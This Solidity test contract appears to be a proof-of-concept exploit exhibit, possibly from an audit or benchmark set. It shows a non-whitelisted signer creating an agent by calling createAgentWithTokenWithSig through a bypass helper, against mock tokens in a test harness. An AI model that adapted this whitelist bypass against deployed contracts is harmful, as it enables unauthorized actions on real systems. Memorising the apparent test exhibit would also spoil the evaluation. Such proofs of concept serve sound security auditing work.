// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_201_L09_r1 is ExhibitHarness {
    function _setupPayment(address token, uint256 cost) private {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, cost);
    }

    function _fundAndApprove(address signer, address token, uint256 amount) private {
        mockToken.mint(signer, amount);
        vm.prank(signer);
        mockToken.approve(address(blueprint), amount);
    }

    function _makeSig(uint256 pk, bytes32 pid, string memory base64Proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address token = address(mockToken);
        _setupPayment(token, 100);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(signer), "signer is whitelisted");

        _fundAndApprove(signer, token, 1000);

        bytes32 pid = bytes32(uint256(0x123456));
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        bytes memory sig = _makeSig(pk, pid, base64Proposal, serverURL);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithTokenWithSig.selector,
            pid,
            base64Proposal,
            address(0),
            serverURL,
            token,
            sig
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentWithTokenWithSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getLatestUserProjectID(signer), pid, "agent not created for signer");
    }
}
